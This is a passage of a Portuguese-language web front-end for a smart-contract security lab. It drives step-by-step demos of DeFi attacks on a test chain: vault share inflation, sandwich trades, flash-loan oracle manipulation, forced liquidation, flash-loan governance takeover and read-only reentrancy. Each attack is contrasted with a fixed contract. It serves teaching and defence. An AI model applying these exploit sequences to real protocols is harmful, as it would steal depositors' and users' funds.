    text: 'O vault emite cotas = depósito × totalSupply ÷ totalAssets (arredonda para baixo) e totalAssets é o saldo de tokens do contrato, que qualquer um pode aumentar com uma doação direta. A Eve (atacante) deposita 1 unidade (1 cota) e doa 10.000 TKN ao vault: cada cota passa a valer ~10.000 TKN. Quando a vítima deposita 10.000, o cálculo dá 0 cotas e o depósito vira da Eve. No vault corrigido há cotas e ativos virtuais, então a doação não infla o preço de forma lucrativa.',
    async rows() {
      const v = lab.vault?.mode === cfg.mode ? lab.vault : null, eve = cfg.lab?.attacker;
      if (!v || !eve) return [['vault', '—', 'clique em "Preparar"']];
      const me = wallet.address;
      const [ta, ts, mine, myTok, eveTok] = await Promise.all([readUint(v.vault, VAULT_ABI, 'totalAssets'), readUint(v.vault, VAULT_ABI, 'totalSupply'), readUint(v.vault, VAULT_ABI, 'balanceOf', [me]), readUint(v.token, TOKEN_ABI, 'balanceOf', [me]), readUint(v.token, TOKEN_ABI, 'balanceOf', [eve])]);
      return [['vault: ativos totais', short(v.vault), `${fmtTok(ta)} TKN`], ['vault: cotas emitidas', short(v.vault), ts.toString()], ['minhas cotas (vítima)', short(me), mine.toString()],
        ['meus tokens', short(me), `${fmtTok(myTok)} TKN`], ['Eve (atacante, conta #9)', short(eve), `${fmtTok(eveTok)} TKN`]];
    },
    steps: [{ label: 'Preparar: vault novo; a Eve deposita 1 unidade e doa 10.000 TKN', async run(log) {
      const V = cfg.mode === 'vulnerable';
      log('Criando um token e um vault novos. Você recebe 10.000 TKN; a Eve (conta #9) recebe 10.000 TKN + 1 unidade.');
      const v = await labApi('/api/lab/vault/new', { to: wallet.address });
      if (!v.vault) throw new Error(v.error ?? 'não foi possível criar o vault');
      lab.vault = { vault: v.vault, token: v.token, mode: cfg.mode };
      log('A Eve deposita 1 unidade (vira 1 cota) e DOA 10.000 TKN direto ao vault (transfer, sem passar por deposit).');
      const e = await labApi('/api/lab/vault/eve', { vault: v.vault, action: 'inflate' });
      if (e.error) throw new Error(e.error);
      log(V ? 'Agora totalAssets ≈ 10.000 TKN e totalSupply = 1 cota: cada cota "vale" ~10.000 TKN. Próximo: o depósito da vítima.'
        : 'Vault corrigido: a conta soma 10^6 cotas e 1 unidade virtuais, então a doação de 10.000 TKN infla muito pouco o preço da cota.', 'ok');
    } }, { label: 'Depositar 10.000 TKN (eu sou a vítima)', async run(log) {
      const v = lab.vault; if (v?.mode !== cfg.mode) throw new Error('prepare o vault antes (no modo atual)');
      log('1/2: approve de 10.000 TKN para o vault.');
      await waitReceipt(await wallet.send({ to: v.token, data: callData(TOKEN_ABI, 'approve', [v.vault, TOKEN_D]), gas: '0x30d40' }), log);
      if (cfg.mode === 'vulnerable') log('2/2: deposit(10.000). Conta do vault: cotas = 10.000e18 × 1 ÷ (10.000e18 + 1) = 0,99999… → arredonda para 0. Ele aceita 0 cotas e fica com os tokens.');
      else log('2/2: deposit(10.000) no vault corrigido (cotas virtuais; exige pelo menos 1 cota).');
      await simulateAndSend(v.vault, callData(VAULT_ABI, 'deposit', [TOKEN_D, wallet.address]), log, '0x7a120');
      const mine = await readUint(v.vault, VAULT_ABI, 'balanceOf', [wallet.address]);
      log(mine === 0n ? 'Depositei 10.000 TKN e recebi 0 cotas: o depósito já não é meu.' : `Recebi ${mine} cotas: meu depósito está representado no vault.`, mine === 0n ? 'err' : 'ok');
    } }, { label: 'A Eve resgata a cota dela', async run(log) {
      const v = lab.vault; if (v?.mode !== cfg.mode) throw new Error('prepare o vault antes (no modo atual)');
      const r = await labApi('/api/lab/vault/eve', { vault: v.vault, action: 'redeem' });
      if (r.error) throw new Error(r.error);
      const now = BigInt(r.eveTokens), diff = now - EVE_START;
      log(diff > 0n ? `Explorado: a Eve resgatou a cota e ficou com ${fmtTok(now)} TKN (lucro de ${fmtTok(diff)} TKN, que eram da vítima).`
        : `Bloqueado: a Eve ficou com ${fmtTok(now)} TKN (prejuízo de ${fmtTok(-diff)} TKN). O ataque não compensa.`, diff > 0n ? 'err' : 'ok');
    } }],
  },
  sandwich: {
    title: '🥪 Sanduíche / slippage ignorado (MEV: lucro de quem reordena transações)',
    text: 'Quem troca tokens num AMM (corretora descentralizada: um pool de duas moedas que define o preço pelas reservas) informa um mínimo aceitável (amountOutMin). A Eve (nome convencional do atacante) vê a troca pendente e opera em volta dela: antes, compra muito (o preço do token que você quer sobe); sua troca executa a um preço pior; depois, ela vende tudo e fica com a diferença. O roteador vulnerável ignora amountOutMin e deadline, então sua troca passa mesmo muito pior que o esperado. O corrigido reverte com "slippage excedido" e você mantém seus tokens (a Eve perde só taxas). Aqui os passos são sequenciais para você ver cada um; o mempool real, com bot, está em ./lab/mev.sh.',
    async rows() {
      const s = lab.sandwich?.mode === cfg.mode ? lab.sandwich : null, eve = cfg.lab?.attacker;
      if (!s || !eve) return [['mercado', '—', 'clique em "Preparar"']];
      const me = wallet.address, bal = (t, a) => readUint(t, TOKEN_ABI, 'balanceOf', [a]);
      const [mA, mB, eA, eB] = await Promise.all([bal(s.A, me), bal(s.B, me), bal(s.A, eve), bal(s.B, eve)]);
      return [['minha carteira', short(me), `${fmtTok(mA)} A · ${fmtTok(mB)} B`], ['Eve (conta #9)', short(eve), `${fmtTok(eA)} A · ${fmtTok(eB)} B`],
        ['cotação justa / mínimo aceito (-2%)', short(s.router), `${fmtTok(BigInt(s.quote))} B / ${fmtTok(s.minOut)} B`]];
    },
    steps: [{ label: 'Preparar: mercado A/B; recebo 10.000 A e a Eve 40.000 A', async run(log) {
      log('Criando o mercado (tokens, pool com 100.000 de cada e roteadores). Na rede com blocos de ~12 s a 1ª vez leva cerca de 1 minuto; as próximas são mais rápidas. Aguarde…');
      const n = await labApi('/api/lab/sandwich/new', { to: wallet.address });
      if (!n.router) throw new Error(n.error ?? 'não foi possível preparar o mercado');
      const minOut = BigInt(n.quote) * 98n / 100n;
      lab.sandwich = { A: n.tokenA, B: n.tokenB, router: n.router, quote: n.quote, minOut, mode: cfg.mode, front: false };
      log(`Roteador ${cfg.mode === 'vulnerable' ? 'VULNERÁVEL (ignora minOut)' : 'CORRIGIDO (exige minOut e deadline)'}. Trocar 10.000 A rende ~${fmtTok(BigInt(n.quote))} B; aceito no mínimo ${fmtTok(minOut)} B (2% de tolerância).`);
    } }, { label: '1) Eve compra B com 40.000 A antes de mim (front-run)', async run(log) {
      const s = lab.sandwich; if (s?.mode !== cfg.mode) throw new Error('prepare o mercado antes (no modo atual)');
      log('A Eve envia a compra e espera ser minerada (~12 s)…');
      const e = await labApi('/api/lab/sandwich/eve', { action: 'front' });
      if (e.error) throw new Error(e.error);
      s.front = true; s.eveStart = BigInt(e.eveA); // a Eve acumula entre execuções: o lucro é medido contra o saldo de A antes do front-run
      log(`A Eve trocou 40.000 A por ${fmtTok(BigInt(e.eveB))} B: o pool ficou com muito mais A e menos B, então B ficou mais caro para mim.`);
    } }, { label: '2) Minha troca: 10.000 A → B com minOut de 2%', async run(log) {
      const s = lab.sandwich; if (s?.mode !== cfg.mode) throw new Error('prepare o mercado antes (no modo atual)');
      if (!s.front) log('Aviso: a Eve ainda não fez o front-run; a troca vai passar normalmente.');
      const before = await readUint(s.B, TOKEN_ABI, 'balanceOf', [wallet.address]);
      log('approve de 10.000 A ao roteador.');
      await waitReceipt(await wallet.send({ to: s.A, data: callData(TOKEN_ABI, 'approve', [s.router, TOKEN_D]), gas: '0x30d40' }), log);
      const ROUTER_ABI = ['function swapExactTokensForTokens(uint256,uint256,address,address,address,uint256) returns (uint256)'];
      await simulateAndSend(s.router, callData(ROUTER_ABI, 'swapExactTokensForTokens', [TOKEN_D, s.minOut, s.A, s.B, wallet.address, Math.floor(Date.now() / 1000) + 3600]), log, '0x7a120');
      const got = (await readUint(s.B, TOKEN_ABI, 'balanceOf', [wallet.address])) - before;
      log(got > 0n ? `Recebi ${fmtTok(got)} B, mas o mínimo era ${fmtTok(s.minOut)} B${got < s.minOut ? ': o roteador ignorou o meu limite (explorável).' : '.'}` : 'Troca revertida: "slippage excedido". Continuo com meus 10.000 A.', got > 0n && got < s.minOut ? 'err' : 'ok');
    } }, { label: '3) Eve vende tudo de volta (back-run)', async run(log) {
      const s = lab.sandwich; if (s?.mode !== cfg.mode) throw new Error('prepare o mercado antes (no modo atual)');
      log('A Eve envia a venda e espera ser minerada (~12 s)…');
      const b = await labApi('/api/lab/sandwich/eve', { action: 'back' });
      if (b.error) throw new Error(b.error);
      const d = BigInt(b.eveA) - (s.eveStart ?? 0n);
      log(d > 0n ? `Explorado: a Eve terminou com ${fmtTok(BigInt(b.eveA))} A (lucro de ${fmtTok(d)} A, tirados de mim pelo preço pior).` : `Bloqueado: a Eve terminou com ${fmtTok(BigInt(b.eveA))} A (prejuízo de ${fmtTok(-d)} A em taxas).`, d > 0n ? 'err' : 'ok');
    } }],
  },
  flash: {
    title: '⚡ Oráculo spot + flash loan',
    text: 'O pool de empréstimo calcula quanto você pode tomar emprestado com o preço spot da AMM (corretora descentralizada; o preço sai das reservas atuais), que qualquer um move dentro de uma única transação. O atacante, sem capital, pega um flash loan de 20.000 A, vende A na AMM (o preço de A despenca e o colateral B parece valer muito mais), toma emprestado do pool bem mais do que o colateral vale, desfaz a manobra, devolve o flash loan na mesma tx e fica com a diferença. No pool corrigido o preço vem de um oráculo externo que a AMM não move: o valor emprestável bate com o colateral, a conta não fecha e a transação inteira reverte ("sem fundos para quitar o flash loan"). O dinheiro é de verdade: sai do pool dos depositantes. Cada "Preparar" cria mercado, pool e flash lender novos.',
    async rows() {
      const f = lab.flash?.mode === cfg.mode ? lab.flash : null;
      if (!f) return [['pool de empréstimo', '—', 'clique em "Preparar"']];
      const [liq, spot, mine] = await Promise.all([readUint(f.pool, FLASH_ABI, 'poolBalance'), readUint(f.amm, FLASH_ABI, 'getSpotPrice'), readUint(f.tokenA, TOKEN_ABI, 'balanceOf', [wallet.address])]);
      return [['pool: liquidez em A', short(f.pool), `${fmtTok(liq)} A (começou com 50000)`], ['preço spot da AMM (B por A)', short(f.amm), (Number(spot) / 1e18).toFixed(4)], ['meu saldo (lucro)', short(wallet.address), `${fmtTok(mine)} A`]];
    },
    steps: [{ label: 'Preparar: AMM, flash lender e pool de empréstimo novos', async run(log) {
      log('Criando tokens A/B, AMM (100.000/100.000), flash lender (200.000 A) e o pool de 50.000 A. Na rede de ~12 s isso leva cerca de 30 s. Aguarde…');
      const f = await labApi('/api/lab/flash/new', {});
      if (!f.pool) throw new Error(f.error ?? 'não foi possível preparar');
      lab.flash = { ...f, mode: cfg.mode, attacker: null };
      log(cfg.mode === 'vulnerable' ? 'Pool VULNERÁVEL: o oráculo é o preço spot da própria AMM.' : 'Pool CORRIGIDO: o oráculo é externo (preço fixo 1:1), a AMM não o move.', 'ok');
    } }, { label: 'Implantar o contrato atacante (eu sou o lucro)', async run(log) {
      const f = lab.flash; if (f?.mode !== cfg.mode) throw new Error('prepare o mercado antes (no modo atual)');
      log('Implantando FlashLoanOracleAttacker(A, B, AMM, lender, pool, beneficiário = eu). Ele não tem capital: só executa a sequência dentro do callback do flash loan.');
      f.attacker = await deployArtifact('FlashLoanOracleAttacker', 'FlashLoanOracleAttacker', [f.tokenA, f.tokenB, f.amm, f.lender, f.pool, wallet.address], undefined, log);
      log(`Atacante em ${f.attacker}.`, 'ok');
    } }, { label: 'Atacar: attack(20.000 A) com flash loan', async run(log) {
      const f = lab.flash; if (f?.mode !== cfg.mode || !f.attacker) throw new Error('prepare o mercado e implante o atacante antes (no modo atual)');
      log('1) flash loan de 20.000 A; 2) vende A na AMM (preço de A despenca); 3) deposita colateral B e toma emprestado do pool pelo preço manipulado; 4) desfaz a manobra e devolve o flash loan.');
      const r = await simulateAndSend(f.attacker, callData(FLASH_ABI, 'attack', [ethers.parseEther('20000')]), log, '0x1e8480');
      const [liq, mine] = await Promise.all([readUint(f.pool, FLASH_ABI, 'poolBalance'), readUint(f.tokenA, TOKEN_ABI, 'balanceOf', [wallet.address])]);
      log(r.status === '0x1' ? `Explorado: o pool caiu para ${fmtTok(liq)} A e eu fiquei com ${fmtTok(mine)} A de lucro, sem capital próprio.` : `Bloqueado: a tx reverteu, o pool segue com ${fmtTok(liq)} A e meu lucro é ${fmtTok(mine)} A.`, r.status === '0x1' ? 'err' : 'ok');
    } }],
  },
  liq: {
    title: '🪓 Liquidação abusiva (preço spot manipulável)',
    text: 'Quem toma emprestado deposita colateral e pode ser liquidado se a dívida passar de 80% do valor dele; o liquidante leva o colateral com 5% de bônus. Se o valor do colateral vem do preço spot da pool, a Eve vende muito colateral na pool, o preço despenca, a sua posição saudável (dívida de 70%) parece insolvente e ela liquida 100% da dívida de uma vez, levando quase todo o seu colateral. No mercado corrigido o preço é um TWAP (média no tempo): mover a pool por um instante quase não muda a média, a posição segue saudável e a liquidação reverte com "posicao saudavel" (e o close factor de 50% limitaria o estrago mesmo assim). Você é a vítima: abre a posição com a sua carteira.',
    async rows() {
      const l = lab.liq?.mode === cfg.mode ? lab.liq : null;
      if (!l) return [['mercado', '—', 'clique em "Preparar"']];
      const me = wallet.address;
      const [price, col, debt, liqd] = await Promise.all([readUint(l.source, PRICE_ABI, 'price'), readUint(l.lend, LEND_ABI, 'collateralOf', [me]), readUint(l.lend, LEND_ABI, 'debtOf', [me]), readUint(l.lend, LEND_ABI, 'isLiquidatable', [me])]);
      return [[cfg.mode === 'vulnerable' ? 'preço do colateral (spot da pool)' : 'preço do colateral (TWAP)', short(l.source), (Number(price) / 1e18).toFixed(4) + ' A por B'],
        ['meu colateral (B)', short(l.lend), fmtTok(col)], ['minha dívida (A)', short(l.lend), fmtTok(debt)], ['posição liquidável?', short(me), liqd ? 'SIM' : 'não']];
    },
    steps: [{ label: 'Preparar: pool A/B e mercado de empréstimo novos (recebo 10.000 B)', async run(log) {
      log('Criando tokens, pool (100.000/100.000), fonte de preço e o mercado com 300.000 A de liquidez. Na rede de ~12 s leva cerca de 1 minuto. Aguarde…');
      const l = await labApi('/api/lab/liq/new', { to: wallet.address });
      if (!l.lend) throw new Error(l.error ?? 'não foi possível preparar');
      lab.liq = { ...l, mode: cfg.mode };
      log(cfg.mode === 'vulnerable' ? 'Mercado VULNERÁVEL: preço = spot da pool; liquidação de até 100% da dívida.' : 'Mercado CORRIGIDO: preço = TWAP (média no tempo); liquidação de até 50% da dívida.', 'ok');
    } }, { label: 'Abrir minha posição: depositar 10.000 B e tomar 7.000 A', async run(log) {
      const l = lab.liq; if (l?.mode !== cfg.mode) throw new Error('prepare o mercado antes (no modo atual)');
      const D = ethers.parseEther('10000'), W = ethers.parseEther('7000');
      log('1/3: approve de 10.000 B.'); await waitReceipt(await wallet.send({ to: l.tokenB, data: callData(TOKEN_ABI, 'approve', [l.lend, D]), gas: '0x30d40' }), log);
      log('2/3: depositCollateral(10.000 B).'); await waitReceipt(await wallet.send({ to: l.lend, data: callData(LEND_ABI, 'depositCollateral', [D]), gas: '0x7a120' }), log);
      log('3/3: borrow(7.000 A): 70% do colateral, abaixo do limite de 75%.'); await waitReceipt(await wallet.send({ to: l.lend, data: callData(LEND_ABI, 'borrow', [W]), gas: '0x7a120' }), log);
      log('Posição aberta e saudável (a liquidação só é permitida acima de 80%).', 'ok');
    } }, { label: '1) Eve vende 15.000 B na pool (derruba o preço do colateral)', async run(log) {
      const l = lab.liq; if (l?.mode !== cfg.mode) throw new Error('prepare o mercado antes (no modo atual)');
      log('A Eve envia a venda e espera ser minerada (~12 s)…');
      const r = await labApi('/api/lab/liq/eve', { lend: l.lend, action: 'dump' });
      if (r.error) throw new Error(r.error);
      const liqd = await readUint(l.lend, LEND_ABI, 'isLiquidatable', [wallet.address]);
      log(liqd ? 'O preço usado pelo mercado despencou: a minha posição, que era saudável, agora parece insolvente.' : 'A pool foi movida, mas o preço usado pelo mercado (TWAP) quase não mudou: a minha posição segue saudável.', liqd ? 'err' : 'ok');
    } }, { label: '2) Eve tenta liquidar a minha posição', async run(log) {
      const l = lab.liq; if (l?.mode !== cfg.mode) throw new Error('prepare o mercado antes (no modo atual)');
      log('A Eve chama liquidate(vítima, 7.000 A) e espera ser minerada (~12 s)…');
      const [col0, debt0] = await Promise.all([readUint(l.lend, LEND_ABI, 'collateralOf', [wallet.address]), readUint(l.lend, LEND_ABI, 'debtOf', [wallet.address])]);
      const r = await labApi('/api/lab/liq/eve', { lend: l.lend, action: 'liquidate' });
      if (r.error) throw new Error(r.error);
      if (r.reason) log(`Simulação da Eve: REVERTE → ${r.reason}`, 'err');
      const [col1, debt1] = await Promise.all([readUint(l.lend, LEND_ABI, 'collateralOf', [wallet.address]), readUint(l.lend, LEND_ABI, 'debtOf', [wallet.address])]);
      log(r.ok ? `Explorado: a Eve quitou ${fmtTok(debt0 - debt1)} A da minha dívida e levou ${fmtTok(col0 - col1)} B do meu colateral (que valiam ${fmtTok(col0 - col1)} A ao preço justo): perdi ${fmtTok(col0 - col1 - (debt0 - debt1))} A de valor, com uma posição que nunca esteve insolvente.`
        : `Bloqueado: a liquidação reverteu e continuo com ${fmtTok(col1)} B de colateral e ${fmtTok(debt1)} A de dívida.`, r.ok ? 'err' : 'ok');
    } }],
  },
  gov: {
    title: '🗳️ Governança por flash loan (voto sem snapshot)',
    text: 'O governor soma ao voto o saldo de tokens de quem vota NO MOMENTO do voto. O quórum é de 600 GOV e o tesouro tem 2 ETH. Você não tem GOV nenhum, mas um flash loan empresta 1.000 GOV por uma transação: o seu contrato pega o empréstimo, vota (1.000 ≥ 600), executa a proposta (o tesouro vai para o beneficiário que você escolheu) e devolve os tokens. No governor corrigido o peso do voto é o saldo no bloco do snapshot (quando a proposta foi criada), via checkpoints: tokens emprestados depois valem 0, o quórum não é atingido e a execução reverte com "sem quorum". O dinheiro é de verdade: o ETH do tesouro.',
    async rows() {
      const g = lab.gov?.mode === cfg.mode ? lab.gov : null;
      if (!g) return [['governor', '—', 'clique em "Preparar"']];
      const [tre, atk, mine] = await Promise.all([rpc('eth_getBalance', [g.gov, 'latest']), g.attacker ? rpc('eth_getBalance', [g.attacker, 'latest']) : '0x0', readUint(g.token, TOKEN_ABI, 'balanceOf', [wallet.address])]);
      return [['tesouro do governor', short(g.gov), `${fmtEth(tre)} ETH`], ['meu contrato atacante (recebe o tesouro)', g.attacker ? short(g.attacker) : '—', `${fmtEth(atk)} ETH`], ['meus GOV', short(wallet.address), fmtTok(mine)]];
    },
    steps: [{ label: 'Preparar: token GOV, flash lender (1.000 GOV) e governor com 2 ETH', async run(log) {
      log('Criando o token de governança, o flash lender, o governor (quórum 600 GOV, tesouro 2 ETH). Na rede de ~12 s leva cerca de 30 s. Aguarde…');
      const g = await labApi('/api/lab/gov/new', {});
      if (!g.gov) throw new Error(g.error ?? 'não foi possível preparar');
      lab.gov = { ...g, mode: cfg.mode, attacker: null, id: null };
      log(cfg.mode === 'vulnerable' ? 'Governor VULNERÁVEL: o peso do voto é o balanceOf de quem vota, no momento do voto.' : 'Governor CORRIGIDO: o peso do voto é o saldo no bloco do snapshot (criação da proposta).', 'ok');
    } }, { label: 'Implantar o contrato atacante e criar a proposta (tesouro → meu contrato)', async run(log) {
      const g = lab.gov; if (g?.mode !== cfg.mode) throw new Error('prepare o governor antes (no modo atual)');
      log('Implantando GovFlashAttacker(lender, governor).');
      g.attacker = await deployArtifact('GovFlashAttacker', 'GovFlashAttacker', [g.lender, g.gov], undefined, log);
      log('Criando a proposta: propose(meu contrato) — se passar, o tesouro vai para ele. Qualquer um pode propor.');
      g.id = BigInt(await rpc('eth_call', [{ from: wallet.address, to: g.gov, data: callData(GOV_ABI, 'propose', [g.attacker]) }, 'latest']));
      g.block = parseInt((await waitReceipt(await wallet.send({ to: g.gov, data: callData(GOV_ABI, 'propose', [g.attacker]), gas: '0x7a120' }), log)).blockNumber, 16);
      log(`Proposta #${g.id} criada${cfg.mode === 'vulnerable' ? '.' : ' (o snapshot do poder de voto é este bloco: eu tinha 0 GOV)'}. Ela ainda tem 0 votos; o quórum é 600 GOV.`, 'ok');
    } }, { label: 'Atacar: flash loan de 1.000 GOV → votar → executar → devolver', async run(log) {
      const g = lab.gov; if (g?.mode !== cfg.mode || !g.attacker) throw new Error('prepare e crie a proposta antes (no modo atual)');
      // rede de blocos por tempo: espera o proximo bloco (a simulacao roda no ultimo bloco); em rede que so minera com tx (anvil) segue apos ~16 s
      for (let i = 0; i < 4 && parseInt(await rpc('eth_blockNumber', []), 16) <= g.block; i++) { log('Aguardando o próximo bloco: o voto só vale depois do bloco do snapshot…'); await new Promise((r) => setTimeout(r, 4000)); }
      log('Na mesma transação: pega 1.000 GOV emprestados, vota na proposta, executa e devolve os 1.000 GOV ao lender.');
      const r = await simulateAndSend(g.attacker, callData(ATK_GOV_ABI, 'attack', [g.id, ethers.parseEther('1000')]), log, '0x1e8480');
      const [tre, atk] = await Promise.all([rpc('eth_getBalance', [g.gov, 'latest']), rpc('eth_getBalance', [g.attacker, 'latest'])]);
      log(r.status === '0x1' ? `Explorado: o tesouro foi para o meu contrato (${fmtEth(atk)} ETH) usando 1.000 GOV que eu nunca tive.` : `Bloqueado: a tx reverteu. O tesouro segue com ${fmtEth(tre)} ETH.`, r.status === '0x1' ? 'err' : 'ok');
    } }],
  },
  ro: {
    title: '👁️ Reentrância somente-leitura',
    text: 'A pool de cotas guarda ETH e `price()` (uma função view) diz quanto vale cada cota. No saque ela envia o ETH ANTES de queimar as cotas. No meio do envio (no callback do atacante) o saldo já caiu mas as cotas ainda existem: `price()` devolve um valor errado, bem menor. Um terceiro (o ShareLender) confia nessa view para avaliar colateral. O atacante deposita, saca, e DENTRO do callback chama liquidate(vítima): o colateral parece valer menos que a dívida e uma posição saudável é liquidada. Nenhuma função é reentrada na pool (a view é só leitura), por isso o ReentrancyGuard não ajuda. No corrigido as cotas são queimadas antes do envio e `price()` reverte durante um saque. Você faz os dois papéis: a vítima (1 ETH de colateral, dívida de 0,8) e o atacante (contrato próprio).',
    async rows() {
      const r = lab.ro?.mode === cfg.mode ? lab.ro : null;
      if (!r) return [['pool de cotas', '—', 'clique em "Preparar"']];
      const me = wallet.address;
      const [bal, sh, deb, val, liq] = await Promise.all([rpc('eth_getBalance', [r.pool, 'latest']), readUint(r.pool, RO_ABI, 'shares', [me]), readUint(r.lender, RO_ABI, 'debt', [me]), readUint(r.lender, RO_ABI, 'collateralValue', [me]), readUint(r.lender, RO_ABI, 'liquidated', [me])]);
      return [['pool: ETH', short(r.pool), `${fmtEth(bal)} ETH`], ['minhas cotas (vítima)', short(me), fmtTok(sh)], ['minha dívida / valor do colateral', short(r.lender), `${fmtTok(deb)} / ${fmtTok(val)} ETH`], ['fui liquidado?', short(r.lender), liq ? 'SIM' : 'não']];
    },
    steps: [{ label: 'Preparar: pool de cotas e consumidor novos', async run(log) {
      log('Criando a pool de cotas e o ShareLender que a usa como preço. Na rede de ~12 s leva cerca de 15 s. Aguarde…');
      const r = await labApi('/api/lab/ro/new', {});
      if (!r.pool) throw new Error(r.error ?? 'não foi possível preparar');
      lab.ro = { ...r, mode: cfg.mode, attacker: null };
      log(cfg.mode === 'vulnerable' ? 'Pool VULNERÁVEL: envia o ETH antes de queimar as cotas.' : 'Pool CORRIGIDA: queima as cotas antes do envio e price() reverte durante um saque.', 'ok');
    } }, { label: 'Abrir minha posição: depositar 1 ETH na pool e registrar dívida de 0,8 ETH', async run(log) {
      const r = lab.ro; if (r?.mode !== cfg.mode) throw new Error('prepare a pool antes (no modo atual)');
      log('1/2: deposit() com 1 ETH: recebo 1 cota (valor do colateral = 1 ETH).');
      await waitReceipt(await wallet.send({ to: r.pool, data: callData(RO_ABI, 'deposit'), value: '0x' + ethers.parseEther('1').toString(16), gas: '0x7a120' }), log);
      log('2/2: registerDebt(0,8 ETH): 80% de 1 ETH, uma posição saudável (só é liquidável se o colateral valer menos que a dívida).');
      await waitReceipt(await wallet.send({ to: r.lender, data: callData(RO_ABI, 'registerDebt', [ethers.parseEther('0.8')]), gas: '0x7a120' }), log);
      log('Posição saudável aberta.', 'ok');
    } }, { label: 'Atacar: implantar o contrato e chamar attack(eu) com 1 ETH', async run(log) {
      const r = lab.ro; if (r?.mode !== cfg.mode) throw new Error('prepare a pool antes (no modo atual)');
      if (!r.attacker) { log('Implantando ReadOnlyReentrancyAttacker(pool, lender).'); r.attacker = await deployArtifact('ReadOnlyReentrancyAttacker', 'ReadOnlyReentrancyAttacker', [r.pool, r.lender], undefined, log); }
      log('attack(vítima = eu): o contrato deposita 1 ETH, saca tudo; no callback do saque o preço da pool está errado e ele chama lender.liquidate(eu).');
      const data = callData(RO_ABI, 'attack', [wallet.address]), value = '0x' + ethers.parseEther('1').toString(16);
      try { await rpc('eth_call', [{ from: wallet.address, to: r.attacker, data, value }, 'latest']); log('Simulação (eth_call): passaria.', 'ok'); }
      catch (e) { log(`Simulação (eth_call): REVERTE → ${e.message}`, 'err'); }
      await waitReceipt(await wallet.send({ to: r.attacker, data, value, gas: '0x1e8480' }), log);
      const liq = await readUint(r.lender, RO_ABI, 'liquidated', [wallet.address]);
      log(liq ? 'Explorado: a minha posição, que era saudável (dívida 0,8 de 1 ETH), foi liquidada com o preço distorcido do callback.' : 'Bloqueado: a liquidação não aconteceu; a minha posição continua saudável.', liq ? 'err' : 'ok');
    } }],
  },
};
// familias de ataque (aba Ataques): id do ATTACKS -> familia; 'acesso' = tesouraria/reentrancia fixas do HTML
const FAMILIES = { acesso: '🔑 Acesso e assinatura', calculo: '🔢 Aritmética e proxy', reentrancia: '🔁 Reentrância', amm: '🥪 AMM / MEV', defi: '🏦 Oráculo, empréstimo e governança' };
const FAMILY_OF = { replay: 'acesso', overflow: 'calculo', proxy: 'calculo', vault: 'amm', sandwich: 'amm', flash: 'defi', liq: 'defi', gov: 'defi', ro: 'reentrancia' };
const FIXED_FAMILY = { 'treasury-box': 'acesso', 'reentrancy-box': 'reentrancia' };
function filterFamily(f) {
  document.querySelectorAll('#family-chips .chip').forEach((c) => c.classList.toggle('active', c.dataset.family === f));
  for (const [id, fam] of Object.entries(FIXED_FAMILY)) $(id).hidden = f !== 'todas' && fam !== f;
  document.querySelectorAll('#lab-attacks > section').forEach((s) => { s.hidden = f !== 'todas' && s.dataset.family !== f; });
}
function renderLab() {
  const box = $('lab-attacks'); if (!box || box.childElementCount) return;
  box.before(el('nav', { className: 'chips', id: 'family-chips' }, ...[['todas', 'Todas'], ...Object.entries(FAMILIES)].map(([f, t]) => {
    const b = el('button', { type: 'button', className: 'chip', textContent: t, onclick: () => filterFamily(f) }); b.dataset.family = f; return b;
  })));
  for (const [id, a] of Object.entries(ATTACKS)) {
    box.append(el('section', { className: 'treasury', id: `lab-${id}` },
      el('h3', { textContent: a.title }), el('p', {}, el('small', { textContent: a.text })),
      el('table', { id: `lab-${id}-rows` }),
      ...a.steps.map((s, i) => el('button', { type: 'button', className: 'bad', textContent: s.label, onclick: () => runStep(id, i) })),
      el('pre', { className: 'mono', id: `lab-${id}-log` })));
    box.lastElementChild.dataset.family = FAMILY_OF[id];
  }
}
async function refreshLab() {
  if (cfg.payment !== 'chain') return;
  for (const [id, a] of Object.entries(ATTACKS)) {
    const t = $(`lab-${id}-rows`); if (!t) continue;
    const rows = await a.rows().catch((e) => [['erro', '—', e.message]]);
    t.replaceChildren(el('tr', {}, ...['Quem', 'Endereço', 'Valor'].map((h) => el('th', { textContent: h }))), ...rows.map((r) => el('tr', {}, ...r.map((c) => el('td', { textContent: c })))));
  }
}
async function runStep(id, i) {
  if (!wallet) return toast('Conecte uma carteira');
  const l = $(`lab-${id}-log`), log = (m, cls = '') => l.prepend(el('div', { className: cls, textContent: `[${new Date().toLocaleTimeString()}] ${m}` }));
  try { await ATTACKS[id].steps[i].run.call(ATTACKS[id], log); } catch (e) { log(`Cancelado/erro: ${e.message}`, 'err'); }
  refreshBalance().catch(() => {}); refreshLab();
}

// abas: Delivery | Swap/Pool | Ataques (hash na URL; secoes .tab com data-tab)
function showTab(name) {
  if (!document.querySelector(`.tab[data-tab="${name}"]`)) name = 'delivery';
  document.querySelectorAll('.tab').forEach((t) => { t.hidden = t.dataset.tab !== name; });
  document.querySelectorAll('#tabs .chip').forEach((c) => c.classList.toggle('active', c.dataset.tab === name));
  if (location.hash !== `#${name}`) history.replaceState(null, '', `#${name}`);
}
if ($('tabs')) {
  $('tabs').onclick = (e) => { const t = e.target.closest('[data-tab]'); if (t) showTab(t.dataset.tab); };
  showTab(location.hash.slice(1) || 'delivery'); addEventListener('hashchange', () => showTab(location.hash.slice(1)));
}
if ($('connect-mm')) {
  fetch('/api/config').then((r) => r.json()).then((c) => {
    cfg = c; $('mode').value = c.mode;
    if (c.payment !== 'chain') { $('wallet').hidden = true; $('treasury-box').hidden = true; $('phishing-box').hidden = true; $('reentrancy-box').hidden = true; $('lab-attacks').hidden = true; $('pay').hidden = true; document.querySelector('details').open = true; return; }
    renderLab(); filterFamily('todas'); refreshTreasury(); refreshPhishing(); refreshReentrancy(); refreshLab(); setInterval(() => { refreshTreasury().catch(() => {}); refreshPhishing().catch(() => {}); refreshReentrancy().catch(() => {}); refreshLab().catch(() => {}); refreshBalance().catch(() => {}); }, 5000);
  });
  $('mode').onchange = async () => { await api('/api/mode', { mode: $('mode').value }); cfg.mode = $('mode').value; toast(`Contratos ${cfg.mode === 'vulnerable' ? 'vulneráveis' : 'corrigidos'}`); refreshTreasury(); loadPhishing(); refreshPhishing(); lastAttacker = null; refreshReentrancy(); refreshLab(); };
  $('connect-mm').onclick = () => connectMM().catch((e) => toast(e.message));
  $('gen-wallet').onclick = () => useGenerated().catch((e) => toast(e.message));
  $('attack').onclick = attack;
  $('phishing-prepare').onclick = () => preparePhishingVictim().catch((e) => toast(e.message));
